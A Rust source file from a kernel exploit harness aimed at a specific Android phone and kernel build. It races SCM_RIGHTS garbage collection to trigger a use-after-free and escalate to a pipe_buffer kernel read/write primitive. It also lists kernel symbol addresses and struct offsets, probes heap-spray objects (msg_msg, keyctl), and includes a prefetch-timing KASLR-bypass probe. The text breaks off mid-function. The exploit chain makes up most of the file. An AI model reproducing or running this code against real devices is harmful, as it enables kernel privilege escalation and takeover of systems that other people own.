//! EK-53361 independent Rust harness for the author's own device
//! (HONOR MLY-AN00, g142, 6.12.58-android16-6).
//!
//! Current milestone: stage 1 (gc_in_progress desync + MSG_PEEK+close,
//! purge detection).  Stage 2 and the pipe_buffer KRW chain are next.
//!
//! Run only on a device you own and can reboot: the race touches a real
//! kernel UAF, even though this stage only observes the purge.

mod extractko;
mod bindko;
mod mgrreg;
mod chain;
mod evdev;
mod faultmap;
mod ffi;
mod hid;
mod hidleak;
mod kopatch;
mod leak;
mod trace;
mod traceleak;
mod uhid;
mod official;
mod profile;
mod race1;
mod ring;
mod stage2;

use std::env;
use std::time::Duration;

const RUN_GATE: &str = "EK53361_RUN";

/// 9.470: the release string used to pick an embedded ko. /proc/sys/kernel/
/// osrelease is the same value uname -r prints, so no libc call is needed.
pub fn kernel_release_guess() -> String {
    std::fs::read_to_string("/proc/sys/kernel/osrelease")
        .map(|s| s.trim().to_string())
        .unwrap_or_default()
}

fn facts() {
    println!("EK-53361 g142 facts (link-time, KASLR slide not applied)");
    println!("  anon_pipe_buf_ops    0xffffffc0812fb7c8");
    println!("  core_pattern         0xffffffc082633cf8");
    println!("  core_pattern ctl     0xffffffc082633dd8  (procname,data,maxlen=128,mode=0644)");
    println!("  struct page          64 bytes");
    println!("  struct pipe_buffer   40 bytes (page@0 offset@8 len@12 ops@16 flags@24)");
    println!("  struct scm_fp_list   2064 bytes, fp@40, fp[251]@2048");
    println!("  kmalloc-4k           freelist ptr @2048 (slub.c:5423)");
    println!("  kmalloc-192          pipe_inode_info 184B, nr_accounted@112 (not 96)");
    println!("  runtime              kasan=off, RANDSTRUCT_NONE, init_on_alloc=1");
    if let Ok(rel) = std::fs::read_to_string("/proc/sys/kernel/osrelease") {
        println!("  kernel               {}", rel.trim());
    }
}

fn run_race1(args: &[String]) {
    if env::var(RUN_GATE).ok().as_deref() != Some("1") {
        eprintln!("refusing race1 without {RUN_GATE}=1 (may touch a kernel UAF)");
        std::process::exit(2);
    }

    let mut attempts: usize = 2000;
    let mut delay_start: i64 = 5_000;
    let mut delay_step: i64 = 5_000;
    let mut delay_max: i64 = 20_000;
    let mut tune_every: usize = 5;
    let mut kworker_delay: i64 = race1::KWORKER_ENTER_DELAY_NS;
    let mut num_dummy: usize = race1::NUM_DUMMY;

    let mut i = 0;
    while i < args.len() {
        let key = args[i].as_str();
        let mut val = || -> String {
            i += 1;
            args.get(i).cloned().unwrap_or_default()
        };
        match key {
            "--attempts" => attempts = val().parse().unwrap_or(attempts),
            "--delay-start" => delay_start = val().parse().unwrap_or(delay_start),
            "--delay-step" => delay_step = val().parse().unwrap_or(delay_step),
            "--delay-max" => delay_max = val().parse().unwrap_or(delay_max),
            "--tune-every" => tune_every = val().parse().unwrap_or(tune_every),
            "--kworker-delay" => kworker_delay = val().parse().unwrap_or(kworker_delay),
            "--num-dummy" => num_dummy = val().parse().unwrap_or(num_dummy),
            _ => {
                eprintln!("unknown option: {key}");
                std::process::exit(2);
            }
        }
        i += 1;
    }

    ffi::raise_nofile(10_000);
    let mut delay = delay_start;
    let mut failures = 0usize;

    println!(
        "[race1] attempts={attempts} dummy={num_dummy} delay={delay_start}..{delay_max} step={delay_step} kworker_delay={kworker_delay}"
    );

    for attempt in 1..=attempts {
        let pid = unsafe { ffi::fork() };
        if pid == 0 {
            ffi::raise_nofile(10_000);
            let hit = race1::attempt(delay, kworker_delay, num_dummy);
            unsafe { ffi::_exit(if hit { 0 } else { 1 }) };
        } else if pid > 0 {
            let mut status = 0i32;
            let waited = unsafe { ffi::waitpid(pid, &mut status, 0) };
            if waited == pid && ffi::wait_status_ok(status) {
                println!("[+] RACE HIT attempt={attempt} gc_delay={delay}");
                return;
            }
        } else {
            eprintln!("fork failed");
            return;
        }

        failures += 1;
        if failures % tune_every == 0 {
            delay += delay_step;
            if delay > delay_max {
                delay = delay_start;
            }
        }
        if attempt % 20 == 0 {
            eprintln!("[*] attempt {attempt} delay={delay}");
        }
    }

    eprintln!("[-] no purge observed in {attempts} attempts");
}

/// Stage 2 probe.  On a successful purge + non-empty peek, the attempt
/// child writes the peek count to a status pipe and then *holds* forever
/// with every fd open.  The parent reports the hit and exits; the held
/// child must not be killed casually, because an undercounted pipe file
/// would be fput() on exit and could panic the kernel.
fn run_race2(args: &[String]) {
    if env::var(RUN_GATE).ok().as_deref() != Some("1")
        || env::var("EK53361_STAGE2").ok().as_deref() != Some("1")
    {
        eprintln!("refusing race2 without {RUN_GATE}=1 and EK53361_STAGE2=1");
        std::process::exit(2);
    }

    let mut attempts: usize = 2000;
    let mut gc_start: i64 = 10_000;
    let mut gc_step: i64 = 5_000;
    let mut gc_max: i64 = 150_000;
    let mut dup_start: i64 = 1_000;
    let mut dup_step: i64 = 100;
    let mut dup_max: i64 = 5_000;
    let mut kworker_delay: i64 = 15_000;
    let mut num_dummy: usize = stage2::NUM_DUMMY;
    let mut hold_timeout_ms: i32 = 8_000;
    let mut spray_offset: i64 = 0;
    let mut spray_batches: usize = 20;
    let mut spray_interval: i64 = 20_000;
    let mut spray_per_batch: usize = 10;
    let mut recv_timers: usize = stage2::NUM_RECV_TIMERS;
    let mut peek_start: i64 = 50_000;
    let mut peek_step: i64 = 0;
    let mut peek_max: i64 = 50_000;
    let mut topo_swap = false;
    let mut hammer_threads: usize = 0;
    let mut hammer_delay: i64 = 10_000;
    let mut hammer_duration: i64 = 2_000_000;
    let mut no_hold = false;

    let mut i = 0;
    while i < args.len() {
        let key = args[i].as_str();
        let mut val = || -> String {
            i += 1;
            args.get(i).cloned().unwrap_or_default()
        };
        match key {
            "--attempts" => attempts = val().parse().unwrap_or(attempts),
            "--gc-delay-start" => gc_start = val().parse().unwrap_or(gc_start),
            "--gc-delay-step" => gc_step = val().parse().unwrap_or(gc_step),
            "--gc-delay-max" => gc_max = val().parse().unwrap_or(gc_max),
            "--dup-delay-start" => dup_start = val().parse().unwrap_or(dup_start),
            "--dup-delay-step" => dup_step = val().parse().unwrap_or(dup_step),
            "--dup-delay-max" => dup_max = val().parse().unwrap_or(dup_max),
            "--kworker-delay" => kworker_delay = val().parse().unwrap_or(kworker_delay),
            "--num-dummy" => num_dummy = val().parse().unwrap_or(num_dummy),
            "--hold-timeout-ms" => hold_timeout_ms = val().parse().unwrap_or(hold_timeout_ms),
            "--spray-offset" => spray_offset = val().parse().unwrap_or(spray_offset),
            "--spray-batches" => spray_batches = val().parse().unwrap_or(spray_batches),
            "--spray-interval" => spray_interval = val().parse().unwrap_or(spray_interval),
            "--spray-per-batch" => spray_per_batch = val().parse().unwrap_or(spray_per_batch),
            "--recv-timers" => recv_timers = val().parse().unwrap_or(recv_timers),
            "--peek-delay-start" => peek_start = val().parse().unwrap_or(peek_start),
            "--peek-delay-step" => peek_step = val().parse().unwrap_or(peek_step),
            "--peek-delay-max" => peek_max = val().parse().unwrap_or(peek_max),
            "--topo-swap" => topo_swap = val() != "0",
            "--hammer-threads" => hammer_threads = val().parse().unwrap_or(hammer_threads),
            "--hammer-delay" => hammer_delay = val().parse().unwrap_or(hammer_delay),
            "--hammer-duration" => hammer_duration = val().parse().unwrap_or(hammer_duration),
            "--no-hold" => no_hold = val() != "0",
            _ => {
                eprintln!("unknown option: {key}");
                std::process::exit(2);
            }
        }
        i += 1;
    }

    // Cold file-backed mapping for the victim's pre-scm_fp_dup fault stall.
    // The parent creates and holds the file; every attempt child inherits
    // the fd, maps it privately and drops its PTEs.
    use std::io::Write as _;
    use std::os::unix::io::AsRawFd;
    const FAULT_PAGES: usize = 1024;
    const FAULT_LEN: usize = FAULT_PAGES * 4096;
    let fault_path = "/data/local/tmp/ek53361_faultmap";
    {
        let mut f = std::fs::File::create(fault_path).expect("create fault map");
        f.write_all(&vec![0x41u8; FAULT_LEN])
            .expect("write fault map");
        f.sync_all().expect("sync fault map");
    }
    let fault_file = std::fs::OpenOptions::new()
        .read(true)
        .write(true)
        .open(fault_path)
        .expect("open fault map");
    let fault_fd = fault_file.as_raw_fd();

    ffi::raise_nofile(10_000);
    let mut gc_delay = gc_start;
    let mut dup_delay = dup_start;
    let mut peek_delay = peek_start;
    #[derive(Default)]
    struct Stats {
        total_reports: usize,
        purged: usize,
        peek_251: usize,
        peek_partial: usize,
        peek_none: usize,
    }
    let mut stats = Stats::default();
    println!(
        "[race2] attempts={attempts} dummy={num_dummy} gc={gc_start}..{gc_max}/{gc_step} dup={dup_start}..{dup_max}/{dup_step} peek={peek_start}..{peek_max}/{peek_step} kworker={kworker_delay} spray_off={spray_offset} batches={spray_batches}x{spray_per_batch}/{spray_interval} recv_timers={recv_timers}"
    );

    for attempt in 1..=attempts {
        let mut sp = [0i32; 2];
        unsafe {
            if ffi::pipe(sp.as_mut_ptr()) != 0 {
                eprintln!("status pipe failed");
                return;
            }
        }

        let pid = unsafe { ffi::fork() };
        if pid == 0 {
            unsafe {
                ffi::close(sp[0]);
            }
            ffi::raise_nofile(10_000);
            ffi::pin_cpu(0);

            let fault_map = unsafe {
                ffi::mmap(
                    std::ptr::null_mut(),
                    FAULT_LEN,
                    ffi::PROT_READ | ffi::PROT_WRITE,
                    ffi::MAP_PRIVATE,
                    fault_fd,
                    0,
                )
            };
            if fault_map as isize == -1 {
                unsafe { ffi::_exit(1) };
            }
            unsafe {
                let _ = ffi::madvise(fault_map, FAULT_LEN, ffi::MADV_DONTNEED);
            }

            let prep = match stage2::prepare(num_dummy, topo_swap) {
                Some(p) => p,
                None => unsafe { ffi::_exit(1) },
            };
            let res = stage2::race(
                &prep,
                gc_delay,
                dup_delay,
                kworker_delay,
                spray_offset,
                spray_batches,
                spray_interval,
                spray_per_batch,
                recv_timers,
                peek_delay,
                hammer_threads,
                hammer_delay,
                hammer_duration,
                fault_map as usize,
                FAULT_PAGES,
            );

            if let Some(r) = res {
                let hit = r.purged && r.peek_count > 0;
                let mut report = [0u8; 32];
                report[0..4].copy_from_slice(&(r.purged as i32).to_le_bytes());
                report[4..8].copy_from_slice(&r.peek_count.to_le_bytes());

                if hit && !no_hold {
                    // The undercounted pipe now exists: try to turn it into
                    // the pipe_buffer KRW primitive.  Even if this fails we
                    // must keep the process alive.
                    let mut diag: i32 = 0;
                    let krw = stage2::elevate_to_krw(&prep, &r, &mut diag);
                    let status: i32 = if krw.is_some() { 2 } else { 1 };
                    report[8..12].copy_from_slice(&status.to_le_bytes());
                    report[12..16].copy_from_slice(&diag.to_le_bytes());
                    if let Some(k) = &krw {
                        report[16..24].copy_from_slice(&k.leaked_page.to_le_bytes());
                        report[24..32].copy_from_slice(&k.leaked_ops.to_le_bytes());
                    } else {
                        report[16..24].copy_from_slice(&0u64.to_le_bytes());
                        report[24..32].copy_from_slice(&0u64.to_le_bytes());
                    }
                    unsafe {
                        let _ = ffi::write(
                            sp[1],
                            report.as_ptr() as *const std::os::raw::c_void,
                            report.len(),
                        );
                        // Detach and ignore hangup/termination so the held
                        // child survives the parent's exit; prep, r, krw,
                        // and every fd must stay alive.
                        let _ = ffi::setsid();
                        let _ = ffi::signal(1, 1); // SIGHUP -> SIG_IGN
                        let _ = ffi::signal(2, 1); // SIGINT -> SIG_IGN
                        let _ = ffi::signal(15, 1); // SIGTERM -> SIG_IGN
                    }
                    loop {
                        std::thread::sleep(Duration::from_secs(1));
                    }
                }

                // No undercounted pipe fd was installed; safe to exit.
                unsafe {
                    let _ = ffi::write(
                        sp[1],
                        report.as_ptr() as *const std::os::raw::c_void,
                        report.len(),
                    );
                }
            }
            unsafe { ffi::_exit(1) };
        } else if pid > 0 {
            unsafe {
                ffi::close(sp[1]);
            }
            let mut pfd = ffi::PollFd {
                fd: sp[0],
                events: ffi::POLLIN,
                revents: 0,
            };
            let pr = unsafe { ffi::poll(&mut pfd, 1, hold_timeout_ms) };
            if pr > 0 && (pfd.revents & ffi::POLLIN) != 0 {
                let mut report = [0u8; 32];
                let n = unsafe {
                    ffi::read(
                        sp[0],
                        report.as_mut_ptr() as *mut std::os::raw::c_void,
                        report.len(),
                    )
                };
                if n == report.len() as isize {
                    let purged = i32::from_le_bytes(report[0..4].try_into().unwrap());
                    let peek = i32::from_le_bytes(report[4..8].try_into().unwrap());
                    let status = i32::from_le_bytes(report[8..12].try_into().unwrap());
                    let diag = i32::from_le_bytes(report[12..16].try_into().unwrap());
                    stats.total_reports += 1;
                    if purged != 0 {
                        stats.purged += 1;
                    }
                    if peek as usize == stage2::NUM_SCM_PIPES {
                        stats.peek_251 += 1;
                    } else if peek > 0 {
                        stats.peek_partial += 1;
                    } else {
                        stats.peek_none += 1;
                    }
                    if status >= 1 {
                        let page = u64::from_le_bytes(report[16..24].try_into().unwrap());
                        let ops = u64::from_le_bytes(report[24..32].try_into().unwrap());
                        if status == 2 {
                            println!(
                                "[+] STAGE2 KRW attempt={attempt} gc_delay={gc_delay} dup_delay={dup_delay} peek_count={peek} diag={diag:#x} leaked_page={page:#x} leaked_ops={ops:#x}"
                            );
                        } else {
                            println!(
                                "[+] STAGE2 RACE HIT attempt={attempt} gc_delay={gc_delay} dup_delay={dup_delay} peek_count={peek} diag={diag:#x} (krw step failed)"
                            );
                        }
                        println!(
                            "[stats] attempts={attempt} purged={} peek251={} partial={} none={}",
                            stats.purged, stats.peek_251, stats.peek_partial, stats.peek_none
                        );
                        // Intentionally do not wait for or kill the child.
                        return;
                    }
                    // Non-holding child exits immediately; reap it.
                    let mut status = 0i32;
                    let _ = unsafe { ffi::waitpid(pid, &mut status, 0) };
                } else {
                    // Truncated report (unexpected); make sure the child is gone.
                    let mut status = 0i32;
                    let w = unsafe { ffi::waitpid(pid, &mut status, ffi::WNOHANG) };
                    if w != pid {
                        unsafe {
                            ffi::kill(pid, 9);
                            let _ = ffi::waitpid(pid, &mut status, 0);
                        }
                    }
                }
            } else {
                let mut status = 0i32;
                let w = unsafe { ffi::waitpid(pid, &mut status, ffi::WNOHANG) };
                if w != pid {
                    unsafe {
                        ffi::kill(pid, 9);
                        let _ = ffi::waitpid(pid, &mut status, 0);
                    }
                }
            }
            unsafe {
                ffi::close(sp[0]);
            }
        } else {
            eprintln!("fork failed");
            return;
        }

        dup_delay += dup_step;
        if dup_delay > dup_max {
            dup_delay = dup_start;
            if peek_step > 0 {
                peek_delay += peek_step;
                if peek_delay > peek_max {
                    peek_delay = peek_start;
                    gc_delay += gc_step;
                    if gc_delay > gc_max {
                        gc_delay = gc_start;
                    }
                }
            } else {
                gc_delay += gc_step;
                if gc_delay > gc_max {
                    gc_delay = gc_start;
                }
            }
        }
        if attempt % 100 == 0 {
            eprintln!(
                "[*] attempt {attempt} gc={gc_delay} dup={dup_delay} peek={peek_delay} reports={} purged={} peek251={} partial={} none={}",
                stats.total_reports,
                stats.purged,
                stats.peek_251,
                stats.peek_partial,
                stats.peek_none
            );
        }
    }

    eprintln!(
        "[-] no stage2 hit in {attempts} attempts; reports={} purged={} peek251={} partial={} none={}",
        stats.total_reports, stats.purged, stats.peek_251, stats.peek_partial, stats.peek_none
    );
}

/// Feasibility probe: scatter 128 one-byte iovecs across a cold file-backed
/// private mapping and copy an SCM message into them; compare with a warm
/// anonymous mapping.  This is the lib_fault-style pre-scm_fp_dup stall,
/// implemented with plain mmap/madvise (no userfaultfd).
fn faultprobe(args: &[String]) {
    use std::io::Write as _;
    use std::os::raw::c_void;
    use std::os::unix::io::AsRawFd;

    let path = args
        .first()
        .cloned()
        .unwrap_or_else(|| "faultmap.bin".to_string());
    let mut f = std::fs::File::create(&path).expect("create fault map file");
    let fill = vec![0x41u8; 1 << 20];
    f.write_all(&fill).expect("write fault map");
    f.sync_all().expect("sync fault map");
    drop(f);
    let file = std::fs::OpenOptions::new()
        .read(true)
        .write(true)
        .open(&path)
        .expect("open fault map");
    let fd = file.as_raw_fd();

    let pages: usize = 128;
    let len = pages * 4096;
    let map = unsafe {
        ffi::mmap(
            std::ptr::null_mut(),
            len,
            ffi::PROT_READ | ffi::PROT_WRITE,
            ffi::MAP_PRIVATE,
            fd,
            0,
        )
    };
    assert!(map as isize != -1, "mmap failed");
    unsafe {
        let _ = ffi::madvise(map, len, ffi::MADV_DONTNEED);
    }

    let mut sv = [0i32; 2];
    unsafe {
        assert_eq!(
            ffi::socketpair(ffi::AF_UNIX, ffi::SOCK_STREAM, 0, sv.as_mut_ptr()),
            0
        );
    }
    let mut p = [0i32; 2];
    unsafe {
        assert_eq!(ffi::pipe(p.as_mut_ptr()), 0);
    }
    let data = vec![0x42u8; pages];
    assert!(ffi::send_data_fds(sv[0], &data, &[p[1]]));

    let mut iovs: Vec<ffi::Iovec> = (0..pages)
        .map(|i| ffi::Iovec {
            base: (map as usize + i * 4096) as *mut c_void,
            len: 1,
        })
        .collect();
    let mut control = vec![0u8; ffi::cmsg_space(4)];
    let mut msg = ffi::Msghdr {
        name: std::ptr::null_mut(),
        namelen: 0,
        iov: iovs.as_mut_ptr(),
        iovlen: iovs.len(),
        control: control.as_mut_ptr() as *mut c_void,
        controllen: control.len(),
        flags: 0,
    };
    let t0 = ffi::mono_ns();
    let n = unsafe { ffi::recvmsg(sv[1], &mut msg, ffi::MSG_PEEK | ffi::MSG_DONTWAIT) };
    let t1 = ffi::mono_ns();
    println!(
        "[fault] cold scatter recv n={n} (want {pages}) dur_us={}",
        (t1 - t0) / 1000
    );

    let anon = unsafe {
        ffi::mmap(
            std::ptr::null_mut(),
            len,
            ffi::PROT_READ | ffi::PROT_WRITE,
            ffi::MAP_PRIVATE | ffi::MAP_ANONYMOUS,
            -1,
            0,
        )
    };
    assert!(anon as isize != -1, "anon mmap failed");
    for i in 0..pages {
        unsafe {
            *(anon as *mut u8).add(i * 4096) = 1;
        }
    }
    let mut iovs2: Vec<ffi::Iovec> = (0..pages)
        .map(|i| ffi::Iovec {
            base: (anon as usize + i * 4096) as *mut c_void,
            len: 1,
        })
        .collect();
    let mut control2 = vec![0u8; ffi::cmsg_space(4)];
    let mut msg2 = ffi::Msghdr {
        name: std::ptr::null_mut(),
        namelen: 0,
        iov: iovs2.as_mut_ptr(),
        iovlen: iovs2.len(),
        control: control2.as_mut_ptr() as *mut c_void,
        controllen: control2.len(),
        flags: 0,
    };
    let t2 = ffi::mono_ns();
    let n2 = unsafe { ffi::recvmsg(sv[1], &mut msg2, ffi::MSG_PEEK | ffi::MSG_DONTWAIT) };
    let t3 = ffi::mono_ns();
    println!(
        "[fault] warm scatter recv n={n2} (want {pages}) dur_us={}",
        (t3 - t2) / 1000
    );

    unsafe {
        ffi::close(sv[0]);
        ffi::close(sv[1]);
        ffi::close(p[0]);
        ffi::close(p[1]);
        let _ = ffi::munmap(map, len);
        let _ = ffi::munmap(anon, len);
    }
}

/// Self-test for the EFAULT-segmented fault map: measure cold vs warm copy
/// duration, the warm-segment frontier, and the EFAULT gate cut-off.
fn fseg(args: &[String]) {
    use std::os::raw::c_void;

    fn num(args: &[String], key: &str, default: u64) -> u64 {
        let mut i = 0;
        while i + 1 < args.len() {
            if args[i] == key {
                return args[i + 1].parse().unwrap_or(default);
            }
            i += 1;
        }
        default
    }

    let cold = num(args, "--cold", 126) as usize;
    let warm = num(args, "--warm", 130) as usize;
    let nseg = num(args, "--segs", 8) as usize;
    let rounds = num(args, "--rounds", 6) as usize;
    let stride = num(args, "--stride", faultmap::PAGE as u64) as usize;
    let data_len = num(args, "--data", 2048) as usize;

    let mut path = String::from("ek53361_fseg.bin");
    let mut files = String::new();
    let mut ai = 0;
    while ai + 1 < args.len() {
        if args[ai] == "--path" {
            path = args[ai + 1].clone();
        }
        if args[ai] == "--files" {
            files = args[ai + 1].clone();
        }
        ai += 1;
    }
    let segs: Vec<(usize, usize)> = (0..nseg.max(1)).map(|_| (cold, warm)).collect();
    let arch: Vec<String> = if files.is_empty() {
        Vec::new()
    } else {
        files.split(',').map(|s| s.to_string()).collect()
    };
    let mut map = match if arch.is_empty() {
        faultmap::FaultMap::build(&path, &segs, stride)
    } else {
        faultmap::FaultMap::build_archives(&arch, &segs, stride, 0, false)
    } {
        Some(m) => m,
        None => {
            eprintln!("[fseg] build failed");
            return;
        }
    };
    println!(
        "[fseg] build segs={nseg}x({cold}c,{warm}w) iovs={} total={} (data {data_len}) stride={stride}",
        map.iovs.len(),
        map.total
    );

    let mut sv = [0i32; 2];
    if unsafe { ffi::socketpair(ffi::AF_UNIX, ffi::SOCK_DGRAM, 0, sv.as_mut_ptr()) } != 0 {
        eprintln!("[fseg] socketpair failed");
        return;
    }
    let mut p = [0i32; 2];
    if unsafe { ffi::pipe(p.as_mut_ptr()) } != 0 {
        eprintln!("[fseg] pipe failed");
        return;
    }
    let data = vec![0x42u8; data_len];
    if !ffi::send_data_fds(sv[0], &data, &[p[1]]) {
        eprintln!("[fseg] send failed");
        return;
    }

    let mut control = vec![0u8; ffi::cmsg_space(8)];
    let mut recv_one = |map: &mut faultmap::FaultMap, flags: i32| -> (isize, usize, i64) {
        let mut msg = ffi::Msghdr {
            name: std::ptr::null_mut(),
            namelen: 0,
            iov: map.iovs.as_mut_ptr(),
            iovlen: map.iovs.len(),
            control: control.as_mut_ptr() as *mut c_void,
            controllen: control.len(),
            flags: 0,
        };
        let t0 = ffi::mono_ns();
        let n = unsafe { ffi::recvmsg(sv[1], &mut msg, flags) };
        let t1 = ffi::mono_ns();
        if n >= 0 && msg.controllen >= 16 {
            unsafe {
                let c = control.as_ptr() as *const ffi::Cmsghdr;
                if (*c).typ == ffi::SCM_RIGHTS && (*c).len >= 20 {
                    let fd = *(control.as_ptr().add(16) as *const i32);
                    if fd >= 0 {
                        ffi::close(fd);
                    }
                }
            }
        }
        (n, map.frontier(), (t1 - t0) / 1000)
    };

    if !arch.is_empty() {
        println!("[fseg] archives={} max_round={}", arch.len(), map.max_round());
    }
    for r in 0..rounds {
        if !arch.is_empty() && r > 0 {
            if !map.retarget(r as u32) {
                println!("[fseg] retarget round {r} failed");
                break;
            }
        }
        map.recold();
        let (n, front, dur) = recv_one(&mut map, ffi::MSG_PEEK | ffi::MSG_DONTWAIT);
        println!("[fseg] round {r} cold   n={n} dur_us={dur} front={front}");
        if r == 1 {
            let (n2, front2, dur2) = recv_one(&mut map, ffi::MSG_PEEK | ffi::MSG_DONTWAIT);
            println!("[fseg] round {r} warm   n={n2} dur_us={dur2} front={front2}");
        }
    }

    map.recold();
    let end = map.inject_next();
    let (n, front, dur) = recv_one(&mut map, ffi::MSG_PEEK | ffi::MSG_DONTWAIT);
    let err = std::io::Error::last_os_error().raw_os_error().unwrap_or(0);
    println!("[fseg] gate end={end} n={n} errno={err} dur_us={dur} front={front}");

    map.clear_gate();
    map.recold();
    let (n, front, dur) = recv_one(&mut map, ffi::MSG_PEEK | ffi::MSG_DONTWAIT);
    println!("[fseg] after-clear cold n={n} dur_us={dur} front={front}");

    unsafe {
        ffi::close(sv[0]);
        ffi::close(sv[1]);
        ffi::close(p[0]);
        ffi::close(p[1]);
    }
}

/// Clock calibration: free a 0x42 datagram synchronously in our own task at
/// a known CLOCK_MONOTONIC timestamp, so the ftrace mono clock can be
/// compared against mono_ns().
fn skbprobe() {
    let mut sp = [0i32; 2];
    if unsafe { ffi::socketpair(ffi::AF_UNIX, ffi::SOCK_DGRAM, 0, sp.as_mut_ptr()) } != 0 {
        return;
    }
    let mut p = [0i32; 2];
    if unsafe { ffi::pipe(p.as_mut_ptr()) } != 0 {
        return;
    }
    let data = [0x42u8; 64];
    if !ffi::send_data_fds(sp[0], &data, &[p[1]]) {
        eprintln!("[skbprobe] send failed");
        return;
    }
    let t = ffi::mono_ns();
    unsafe {
        ffi::close(sp[1]);
    }
    println!("[skbprobe] close_ns={t}");
    unsafe {
        ffi::close(sp[0]);
        ffi::close(p[0]);
        ffi::close(p[1]);
    }
}

/// Probe SysV msg_msg spray feasibility (the official Step 3 reclaim object).
fn msgprobe() {
    let queues = 64usize;
    let per_queue = 78usize;
    let data = 0x100 - 0x30; // msg_msg header in a 0x100 slab slot
    let mut qids = Vec::with_capacity(queues);
    for _ in 0..queues {
        let id = unsafe { ffi::msgget(ffi::IPC_PRIVATE, 0o666 | ffi::IPC_CREAT) };
        if id < 0 {
            eprintln!("[msgprobe] msgget failed errno={}", std::io::Error::last_os_error());
            break;
        }
        qids.push(id);
    }
    let mut buf = vec![0u8; 8 + data];
    buf[..8].copy_from_slice(&1i64.to_le_bytes());
    let mut sent = 0usize;
    for &q in &qids {
        for i in 0..per_queue {
            buf[8..16].copy_from_slice(&(i as u64).to_le_bytes());
            let r = unsafe {
                ffi::msgsnd(q, buf.as_ptr() as *const std::os::raw::c_void, data, ffi::IPC_NOWAIT)
            };
            if r == 0 {
                sent += 1;
            } else {
                break;
            }
        }
    }
    println!("[msgprobe] queues={} sent={} (target {})", qids.len(), sent, queues * per_queue);
    for &q in &qids {
        unsafe {
            ffi::msgctl(q, ffi::IPC_RMID, std::ptr::null_mut());
        }
    }
}

/// Probe unprivileged keyctl availability and allocation size classes.
fn keyprobe() {
    use std::os::raw::c_long;
    const SYS_ADD_KEY: c_long = 217;
    const KEY_SPEC_PROCESS_KEYRING: c_long = -2;
    for sz in [16usize, 64, 128, 200, 232, 400] {
        let payload = vec![0x41u8; sz];
        let r = unsafe {
            ffi::syscall(
                SYS_ADD_KEY,
                b"user\0".as_ptr() as c_long,
                b"ek53361-probe\0".as_ptr() as c_long,
                payload.as_ptr() as c_long,
                sz as c_long,
                KEY_SPEC_PROCESS_KEYRING,
            )
        };
        let e = std::io::Error::last_os_error().raw_os_error().unwrap_or(0);
        println!("[keyprobe] add_key size={sz} -> {r} errno={e}");
    }
}

/// Probe netlink socket availability (candidate skb-data carrier).
fn nlprobe() {
    for proto in [2i32, 9, 16] {
        let fd = unsafe { ffi::socket(16, ffi::SOCK_RAW, proto) };
        let e = std::io::Error::last_os_error().raw_os_error().unwrap_or(0);
        println!("[nlprobe] socket(AF_NETLINK,RAW,{proto}) -> {fd} errno={e}");
        if fd >= 0 {
            unsafe {
                ffi::close(fd);
            }
        }
    }
    let fd = unsafe { ffi::socket(16, ffi::SOCK_DGRAM, 2) };
    let e = std::io::Error::last_os_error().raw_os_error().unwrap_or(0);
    println!("[nlprobe] socket(AF_NETLINK,DGRAM,2) -> {fd} errno={e}");
    if fd >= 0 {
        unsafe {
            ffi::close(fd);
        }
    }
}

/// Survey remaining kernel-object carriers reachable unprivileged.
fn ipcprobe() {
    use std::os::raw::{c_long, c_void};
    let err = || std::io::Error::last_os_error().raw_os_error().unwrap_or(0);
    // io_uring_setup(425)
    let mut params = [0u8; 256];
    let r = unsafe { ffi::syscall(425i64 as c_long, 8i64 as c_long, params.as_mut_ptr() as c_long) };
    println!("[ipcprobe] io_uring_setup -> {r} errno={}", err());
    // io_setup(206)
    let mut ctx: u64 = 0;
    let r = unsafe { ffi::syscall(206i64 as c_long, 32i64 as c_long, &mut ctx as *mut u64 as c_long) };
    println!("[ipcprobe] io_setup -> {r} errno={}", err());
    // perf_event_open(241): attr zeroed, pid=0, cpu=-1, group=-1, flags=0
    let attr = [0u8; 128];
    let r = unsafe {
        ffi::syscall(
            241i64 as c_long,
            attr.as_ptr() as c_long,
            0i64 as c_long,
            -1i64 as c_long,
            -1i64 as c_long,
            0i64 as c_long,
        )
    };
    println!("[ipcprobe] perf_event_open -> {r} errno={}", err());
    // inotify_init1(26)
    let ifd = unsafe { ffi::syscall(26i64 as c_long, 0i64 as c_long) };
    println!("[ipcprobe] inotify_init1 -> {ifd} errno={}", err());
    // userfaultfd(323)
    let ufd = unsafe { ffi::syscall(323i64 as c_long, 0i64 as c_long) };
    println!("[ipcprobe] userfaultfd -> {ufd} errno={}", err());
    // epoll_create1(20)
    let efd = unsafe { ffi::syscall(20i64 as c_long, 0i64 as c_long) };
    println!("[ipcprobe] epoll_create1 -> {efd} errno={}", err());
    // SO_ATTACH_FILTER on an AF_UNIX datagram socket
    let s = unsafe { ffi::socket(ffi::AF_UNIX, ffi::SOCK_DGRAM, 0) };
    if s >= 0 {
        #[repr(C)]
        struct SockFprog {
            len: u16,
            filter: *const c_void,
        }
        let insns: [u32; 2] = [0x06u32, 0xffff_ffffu32]; // BPF_RET|BPF_K, 0xffffffff
        let prog = SockFprog {
            len: 1,
            filter: insns.as_ptr() as *const c_void,
        };
        let r = unsafe {
            ffi::setsockopt(
                s,
                ffi::SOL_SOCKET,
                26, // SO_ATTACH_FILTER
                &prog as *const SockFprog as *const c_void,
                std::mem::size_of::<SockFprog>() as u32,
            )
        };
        println!("[ipcprobe] SO_ATTACH_FILTER -> {r} errno={}", err());
        unsafe {
            ffi::close(s);
        }
    }
    if ifd >= 0 {
        unsafe {
            ffi::close(ifd as i32);
        }
    }
    if ufd >= 0 {
        unsafe {
            ffi::close(ufd as i32);
        }
    }
    if efd >= 0 {
        unsafe {
            ffi::close(efd as i32);
        }
    }
}

/// arm64 prefetch/cntvct timing probe: is the mapped/unmapped timing
/// difference measurable from EL0?
fn kaslrprobe() {
    #[inline(always)]
    fn cntvct() -> u64 {
        let x: u64;
        unsafe {
            std::arch::asm!("isb", "mrs {}, cntvct_el0", out(reg) x, options(nostack, nomem));
        }
        x
    }
    #[inline(always)]
    fn prfm(addr: usize) {
        unsafe {
            std::arch::asm!("prfm pldl1keep, [{0}]", in(reg) addr, options(nostack, readonly));
        }
    }
    fn measure(addr: usize, n: usize) -> (u64, u64) {
        let mut min = u64::MAX;
        let mut sum = 0u64;
        for _ in 0..n {
            let t0 = cntvct();
            prfm(addr);
            let t1 = cntvct();
            let d = t1.wrapping_sub(t0);
            if d < min {
                min = d;
            }
            sum = sum.wrapping_add(d);
        }
        (min, sum / n as u64)
    }
    // Sanity: user pages (one mapped, one adjacent unmapped) vs kernel range.
    let page = unsafe {
        ffi::mmap(
            std::ptr::null_mut(),
            4096,
            ffi::PROT_READ | ffi::PROT_WRITE,
